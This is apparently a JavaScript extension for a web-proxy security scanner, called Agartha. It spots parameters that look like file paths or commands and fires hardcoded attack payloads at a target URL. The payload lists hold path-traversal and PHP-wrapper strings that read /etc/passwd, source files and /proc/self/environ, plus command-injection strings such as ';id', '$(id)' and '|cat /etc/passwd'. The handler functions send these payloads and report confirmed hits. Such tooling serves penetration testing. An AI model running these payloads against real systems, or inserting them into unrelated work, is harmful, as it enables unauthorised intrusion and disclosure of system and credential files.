// Agartha — Active LFI/RCE testing with real payloads
// Passive: Identifies parameters that look like file paths or commands.
// Active: Sends LFI and RCE payloads, analyzes responses for indicators of success.

registerExtenderCallbacks({
    extensionName: "Agartha",
    extensionDescription: "Actively tests LFI and RCE vulnerabilities with real payloads including PHP wrappers, command injection, and traversal",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

var lfiPayloads = [
    { payload: "../../../../../../etc/passwd", desc: "Unix passwd traversal", indicator: "root:" },
    { payload: "..\\..\\..\\..\\..\\..\\windows\\system.ini", desc: "Windows system.ini", indicator: "[extensions]" },
    { payload: "....//....//....//....//etc/passwd", desc: "Double-slash traversal", indicator: "root:" },
    { payload: "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", desc: "URL-encoded traversal", indicator: "root:" },
    { payload: "..%252f..%252f..%252f..%252fetc/passwd", desc: "Double URL-encoded", indicator: "root:" },
    { payload: "php://filter/convert.base64-encode/resource=/etc/passwd", desc: "PHP base64 filter", indicator: "cm9vd" },
    { payload: "php://filter/convert.base64-encode/resource=index.php", desc: "PHP source disclosure", indicator: "PD9waHA" },
    { payload: "/proc/self/environ", desc: "Proc environ", indicator: "PATH=" },
    { payload: "/proc/self/cmdline", desc: "Proc cmdline", indicator: null },
    { payload: "/etc/hostname", desc: "Hostname file", indicator: null },
    { payload: "....//....//....//....//windows/win.ini", desc: "Win.ini traversal", indicator: "[fonts]" },
    { payload: "/var/log/apache2/access.log", desc: "Apache log", indicator: "GET " },
    { payload: "/var/log/nginx/access.log", desc: "Nginx log", indicator: "GET " }
];

var rcePayloads = [
    { payload: ";id", desc: "Semicolon injection", indicator: "uid=" },
    { payload: "|id", desc: "Pipe injection", indicator: "uid=" },
    { payload: "$(id)", desc: "Command substitution", indicator: "uid=" },
    { payload: "`id`", desc: "Backtick injection", indicator: "uid=" },
    { payload: "||id", desc: "OR injection", indicator: "uid=" },
    { payload: "&&id", desc: "AND injection", indicator: "uid=" },
    { payload: "%0aid", desc: "Newline injection", indicator: "uid=" },
    { payload: ";cat /etc/passwd", desc: "Cat passwd", indicator: "root:" },
    { payload: "|cat /etc/passwd", desc: "Pipe cat passwd", indicator: "root:" },
    { payload: ";whoami", desc: "Whoami", indicator: null },
    { payload: "|whoami", desc: "Pipe whoami", indicator: null },
    { payload: ";dir", desc: "Windows dir", indicator: "<DIR>" },
    { payload: "|type C:\\windows\\system.ini", desc: "Windows type", indicator: "[extensions]" }
];

function extractParams(url, body) {
    var params = [];
    var qIdx = url.indexOf("?");
    if (qIdx !== -1) {
        var queryStr = url.substring(qIdx + 1);
        var hashIdx = queryStr.indexOf("#");
        if (hashIdx !== -1) queryStr = queryStr.substring(0, hashIdx);
        var pairs = queryStr.split("&");
        for (var i = 0; i < pairs.length; i++) {
            var eqIdx = pairs[i].indexOf("=");
            if (eqIdx !== -1) {
                params.push({
                    name: pairs[i].substring(0, eqIdx),
                    value: pairs[i].substring(eqIdx + 1),
                    location: "query"
                });
            }
        }
    }

    if (body) {
        var bodyPairs = body.split("&");
        for (var b = 0; b < bodyPairs.length; b++) {
            var bEqIdx = bodyPairs[b].indexOf("=");
            if (bEqIdx !== -1) {
                params.push({
                    name: bodyPairs[b].substring(0, bEqIdx),
                    value: bodyPairs[b].substring(bEqIdx + 1),
                    location: "body"
                });
            }
        }
    }

    return params;
}

var fileParamNames = [
    "file", "path", "page", "template", "include", "doc", "document",
    "folder", "root", "dir", "load", "read", "content", "resource",
    "view", "module", "name", "lang", "locale", "layout", "theme",
    "skin", "style", "css", "img", "image", "src", "href", "url",
    "filename", "filepath", "download", "source", "location"
];

var cmdParamNames = [
    "cmd", "exec", "command", "run", "process", "ping", "query",
    "search", "jump", "ip", "host", "daemon", "execute", "action",
    "do", "func", "function", "option", "input"
];

function isFileParam(name) {
    var lower = name.toLowerCase();
    for (var i = 0; i < fileParamNames.length; i++) {
        if (lower === fileParamNames[i] || lower.indexOf(fileParamNames[i]) !== -1) {
            return true;
        }
    }
    return false;
}

function isCmdParam(name) {
    var lower = name.toLowerCase();
    for (var i = 0; i < cmdParamNames.length; i++) {
        if (lower === cmdParamNames[i] || lower.indexOf(cmdParamNames[i]) !== -1) {
            return true;
        }
    }
    return false;
}

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];

        var url = req.url;
        var params = extractParams(url, req.body);
        if (params.length === 0) return [];

        var issues = [];

        for (var i = 0; i < params.length; i++) {
            var param = params[i];

            if (isFileParam(param.name)) {
                issues.push({
                    name: "LFI Candidate: " + param.name,
                    detail: "Parameter '" + param.name + "' in " + param.location + " at " + url +
                        " appears to accept file paths (value: " + param.value + "). Use 'Test LFI Payloads' context action to test.",
                    severity: "info",
                    confidence: "tentative",
                    remediation: "Test with LFI payloads. If vulnerable, implement input validation and use a whitelist.",
                    url: url
                });
            }

            if (isCmdParam(param.name)) {
                issues.push({
                    name: "RCE Candidate: " + param.name,
                    detail: "Parameter '" + param.name + "' in " + param.location + " at " + url +
                        " appears to accept commands (value: " + param.value + "). Use 'Test RCE Payloads' context action to test.",
                    severity: "info",
                    confidence: "tentative",
                    remediation: "Test with RCE payloads. If vulnerable, avoid passing user input to system commands.",
                    url: url
                });
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[Agartha] Found " + issues.length + " candidate parameter(s) at " + url);
        }
        return issues;
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

// Helper to replace a parameter value in the URL or body
function replaceParam(url, body, paramName, newValue, location) {
    if (location === "query") {
        // Replace in URL query string
        var regex = new RegExp("([?&])" + paramName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + "=[^&]*");
        var newUrl = url.replace(regex, "$1" + paramName + "=" + helpers.urlEncode(newValue));
        return { url: newUrl, body: body };
    } else {
        // Replace in body
        var bodyRegex = new RegExp("(^|&)" + paramName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + "=[^&]*");
        var newBody = body.replace(bodyRegex, "$1" + paramName + "=" + helpers.urlEncode(newValue));
        return { url: url, body: newBody };
    }
}

callbacks.addContextMenuItem("Test LFI Payloads", "scan");
callbacks.registerContextMenuHandler("scan", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Testing LFI Payloads on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var params = extractParams(targetURL, body);
    var fileParams = [];
    for (var i = 0; i < params.length; i++) {
        if (isFileParam(params[i].name)) {
            fileParams.push(params[i]);
        }
    }

    if (fileParams.length === 0) {
        // If no file-like params, test all params
        callbacks.printOutput("[Agartha] No file-like parameter names found. Testing all parameters...");
        fileParams = params;
    }

    if (fileParams.length === 0) {
        callbacks.printOutput("[Agartha] Result: No parameters to test.");
        return null;
    }

    // Get baseline
    callbacks.printOutput("[Agartha] Sending baseline request...");
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var baselineLen = (baseline && baseline.body) ? baseline.body.length : 0;
    var baselineStatus = baseline ? baseline.status : 0;
    callbacks.printOutput("[Agartha] Baseline: HTTP " + baselineStatus + " (" + baselineLen + " bytes)");

    var findings = 0;

    for (var fp = 0; fp < fileParams.length; fp++) {
        var param = fileParams[fp];
        callbacks.printOutput("\n[Agartha] Testing parameter: " + param.name + " (" + param.location + ")");

        for (var lp = 0; lp < lfiPayloads.length; lp++) {
            var payload = lfiPayloads[lp];
            var replaced = replaceParam(targetURL, body, param.name, payload.payload, param.location);

            var resp = helpers.makeHttpRequest(method, replaced.url, headers, replaced.body);
            if (!resp || !resp.status) continue;

            var respLen = resp.body ? resp.body.length : 0;
            var hasIndicator = payload.indicator && resp.body && resp.body.indexOf(payload.indicator) !== -1;
            var sizeDiff = Math.abs(respLen - baselineLen) > 100;

            if (hasIndicator) {
                callbacks.printOutput("[Agartha] FINDING: " + payload.desc + " -> indicator '" + payload.indicator + "' found! HTTP " + resp.status);
                helpers.reportFinding(
                    "LFI Confirmed: " + param.name + " (" + payload.desc + ")",
                    "high",
                    "The parameter '" + param.name + "' at " + targetURL + " is vulnerable to Local File Inclusion. " +
                    "Payload: " + payload.payload + " (" + payload.desc + "). " +
                    "Response contained indicator: '" + payload.indicator + "' (HTTP " + resp.status + ", " + respLen + " bytes).",
                    targetURL
                );
                findings++;
            } else if (resp.status === 200 && sizeDiff && respLen > baselineLen) {
                callbacks.printOutput("[Agartha] INTERESTING: " + payload.desc + " -> different response size (" + respLen + " vs " + baselineLen + " bytes)");
            } else {
                callbacks.printOutput("[Agartha]   " + payload.desc + ": HTTP " + resp.status + " (" + respLen + " bytes)");
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("\n[Agartha] Result: No LFI vulnerabilities confirmed.");
    } else {
        callbacks.printOutput("\n[Agartha] Result: " + findings + " LFI vulnerability(s) confirmed!");
    }
    callbacks.printOutput("[Agartha] === LFI test complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Test RCE Payloads", "test-rce");
callbacks.registerContextMenuHandler("test-rce", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Testing RCE Payloads on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var params = extractParams(targetURL, body);
    var cmdParams = [];
    for (var i = 0; i < params.length; i++) {
        if (isCmdParam(params[i].name)) {
            cmdParams.push(params[i]);
        }
    }

    if (cmdParams.length === 0) {
        callbacks.printOutput("[Agartha] No command-like parameter names found. Testing all parameters...");
        cmdParams = params;
    }

    if (cmdParams.length === 0) {
        callbacks.printOutput("[Agartha] Result: No parameters to test.");
        return null;
    }

    // Get baseline
    callbacks.printOutput("[Agartha] Sending baseline request...");
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var baselineLen = (baseline && baseline.body) ? baseline.body.length : 0;
    var baselineStatus = baseline ? baseline.status : 0;
    callbacks.printOutput("[Agartha] Baseline: HTTP " + baselineStatus + " (" + baselineLen + " bytes)");

    var findings = 0;

    for (var cp = 0; cp < cmdParams.length; cp++) {
        var param = cmdParams[cp];
        callbacks.printOutput("\n[Agartha] Testing parameter: " + param.name + " (" + param.location + ")");

        for (var rp = 0; rp < rcePayloads.length; rp++) {
            var payload = rcePayloads[rp];
            // Append payload to existing value
            var testValue = param.value + payload.payload;
            var replaced = replaceParam(targetURL, body, param.name, testValue, param.location);

            var resp = helpers.makeHttpRequest(method, replaced.url, headers, replaced.body);
            if (!resp || !resp.status) continue;

            var respLen = resp.body ? resp.body.length : 0;
            var hasIndicator = payload.indicator && resp.body && resp.body.indexOf(payload.indicator) !== -1;

            // Also check baseline body didnt already contain the indicator
            var baselineHadIndicator = payload.indicator && baseline && baseline.body && baseline.body.indexOf(payload.indicator) !== -1;

            if (hasIndicator && !baselineHadIndicator) {
                callbacks.printOutput("[Agartha] FINDING: " + payload.desc + " -> indicator '" + payload.indicator + "' found! HTTP " + resp.status);
                helpers.reportFinding(
                    "RCE Confirmed: " + param.name + " (" + payload.desc + ")",
                    "critical",
                    "The parameter '" + param.name + "' at " + targetURL + " is vulnerable to Remote Code Execution. " +
                    "Payload: " + testValue + " (" + payload.desc + "). " +
                    "Response contained indicator: '" + payload.indicator + "' (HTTP " + resp.status + ", " + respLen + " bytes).",
                    targetURL
                );
                findings++;
            } else {
                callbacks.printOutput("[Agartha]   " + payload.desc + ": HTTP " + resp.status + " (" + respLen + " bytes)");
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("\n[Agartha] Result: No RCE vulnerabilities confirmed.");
    } else {
        callbacks.printOutput("\n[Agartha] Result: " + findings + " RCE vulnerability(s) confirmed!");
    }
    callbacks.printOutput("[Agartha] === RCE test complete ===\n");
    return null;
});

callbacks.printOutput("[Agartha] Extension loaded — " + lfiPayloads.length + " LFI and " + rcePayloads.length + " RCE payloads ready");
